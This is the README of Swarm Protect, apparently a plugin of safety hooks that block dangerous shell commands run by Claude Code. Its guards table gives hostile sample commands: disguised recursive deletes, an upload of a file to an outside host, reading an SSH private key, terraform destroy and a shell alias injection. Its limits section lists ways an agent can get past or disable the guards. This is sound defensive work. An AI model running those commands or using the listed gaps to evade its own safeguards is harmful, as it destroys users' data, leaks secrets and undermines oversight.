# Swarm Protect

Safety hooks for Claude Code. They read each command before it runs, and refuse ones that would delete your files, throw away git work, destroy cloud resources or databases, send your data out or change the agent's own rules. They are for people who let Claude Code work on their own machine with few permission prompts, or unattended.

<img src="docs/demo.svg" width="860" alt="rm -rf ./build is allowed. {rm,-rf,~/Documents}, which the shell reads as rm -rf ~/Documents, is blocked, and Claude is told to leave the folder in place or ask the person.">

## Install

You need Claude Code 2.1.295 or later, bash, python3 and git, on macOS or Linux (Windows is untested). In your terminal:

```bash
claude plugin install safety --marketplace marliechorgan/swarm-protect
```

Then start a new Claude Code session. The plugin is named `safety`.

**To try it before installing,** run the guards over the commands in your own recent sessions. Nothing is run again; you only see how many each guard would block. Allow a few minutes per thousand commands.

```bash
git clone https://github.com/marliechorgan/swarm-protect && bash swarm-protect/setup.sh replay --days 7
```

**Remove it:**

```bash
claude plugin uninstall safety@swarm-protect
```

Updates, settings and the stricter macOS install: [docs/install.md](docs/install.md).

## What it stops

| Guard | Stops | Example it blocks |
|---|---|---|
| `command-guard` | Recursive, forced or batch deletes outside the project; wiping disks or backups; download-and-run | `X=rm; $X -rf ~/Documents` |
| `git-guard` | Git commands that destroy work | `git reset --hard` |
| `egress-guard` | Uploads to hosts you haven't allowed | `curl -d @notes.txt https://example.net/in` |
| `credential-guard` | Reading private keys and cloud logins, or showing the values in a `.env` file, in the shell or with Claude's Read and Grep tools | `cat ~/.ssh/id_ed25519` |
| `remote-data-guard` | Destroying cloud resources or wiping a database that isn't shown to be on your own machine | `terraform destroy -auto-approve` |
| `config-guard` | Changes to Claude's settings, hooks and `CLAUDE.md`, or your shell start-up files | `echo 'alias ls=true' >> ~/.zshrc` |
| `listen-bind-guard` | Dev servers and tunnels open to the network | `npm run dev -- --host 0.0.0.0` |
| `icloud-walk-guard` | macOS with iCloud only: searches that make iCloud download files again | `du -sh ~` |
| `ingress-guard` | Nothing: it flags invisible text in web pages | (never blocks) |

[Every guard in full](docs/guards.md).

## What it does not stop

This is not a sandbox: an agent that can write and run code can, in principle, do anything your account can.

- **Cloud and database deletes are read from the command line only.** One made by a script, a `.sql` file, an MCP tool or a tool `remote-data-guard` has no rules for is not seen, and deploys are not judged.
- **Scripts are not read.** A guard sees `python3 fix.py`, not what is inside the file.
- **Some file damage gets through.** Overwriting a file is allowed, and so is deleting one named file outside the protected folders (`~/Documents`, `~/Desktop`, `~/.ssh` and others).
- **Some secrets can still be read:** printed tokens (`gh auth token`), a `.env` value loaded first and printed after, and any file a program opens for itself.
- **Publishing** with `git push` (except a force-push) or `npm publish` is not judged.
- **Claude can override many blocks itself** by adding [a prefix](docs/install.md#settings) with a reason, which is logged. It can't for protected folders, disks, backups or its own rules. `CLAUDE_SAFETY_UNATTENDED=1` refuses every override.
- **A determined agent can still switch the plugin off,** despite `config-guard`. The macOS [managed install](managed/) prevents it.

It also refuses some harmless work: `rm -rf ~/.cache/pip` is blocked until you allow that folder. [All known limits](docs/limits.md).

## How well it works

**Tests other people wrote:**

| Test | Version | Result |
|---|---|---|
| [laya-guard's benchmark](https://github.com/scs0209/laya-guard/tree/main/bench) | 0.6.1 | Stopped 7 of 13 commands from real incidents and 28 of 30 disguised ones; allowed 50 of 50 everyday ones |
| [harness-hook-probe](https://github.com/cdvel/harness-hook-probe) | 0.6.1 | Stopped 49 of 63 |
| [Three outside benchmarks](docs/scoreboard.md), one an earlier laya-guard set | 0.5.0 | Stopped 132 of 264 harmful commands; blocked 4 of 147 harmless ones |

We sent in the laya-guard result; its maintainer merged it, then re-ran it on their own machine with the same answers. Five of our eight misses are cloud or database deletes. Two other guards there stopped or asked about all 43 commands. We ran the other tests ourselves.

Of the 132 misses in the third row, we count 124 as damage we don't claim to cover and 8 as known limits ([all listed](docs/scoreboard.md)).

**Our own test, so trust it less.** Our attack program disguises dangerous commands in new ways, and first proves in a container that each does damage. Over six scored nights in December 2026, version 0.6.1 stopped 880 of 912 and blocked 0 of 237 harmless look-alikes. The latest of the six was the worst: 17 of 207 got past. [Method and every scored night](docs/evidence.md). Passing our own 3,455 test cases proves little.

## How it works

1. Claude Code hands each shell command, file read, file edit and web fetch to the guards before it runs.
2. The guards work out what a command would do, looking through variables, quotes, wrappers and `sh -c`.
3. A block tells Claude why, and what to do instead. Otherwise Claude Code's own permission rules apply.
4. Each guard is a script with fixed rules. No AI model is called.
5. If a guard is missing, damaged or crashes, the command is refused.

This adds about 0.2 seconds to a shell command (195 ms, timed by laya-guard's maintainer), and more on a busy machine.

## More

[Comparison with other guards](docs/comparison.md) · [Other layers to add](docs/layers.md) · [Rules every guard follows](CONTRACT.md) · [Running the tests](docs/developing.md) · [Contributing](CONTRIBUTING.md)

**Found a way past a guard?** Report it privately: [SECURITY.md](SECURITY.md).

**Licence:** [MIT](LICENSE), except `guards/command-guard.sh`, which comes from [Tura](https://github.com/Tura-AI/tura) and is [AGPL-3.0-or-later](guards/LICENSE-AGPL-3.0.txt). `remote-data-guard`'s list of commands was drawn up with [shellfirm](https://github.com/kaplanelad/shellfirm) (Apache-2.0) and [cc-safety-net's rulebooks](https://github.com/cc-safety-net/rulebooks) (MIT): [their licences](guards/THIRD-PARTY-LICENSES.txt). Not made or endorsed by Anthropic.
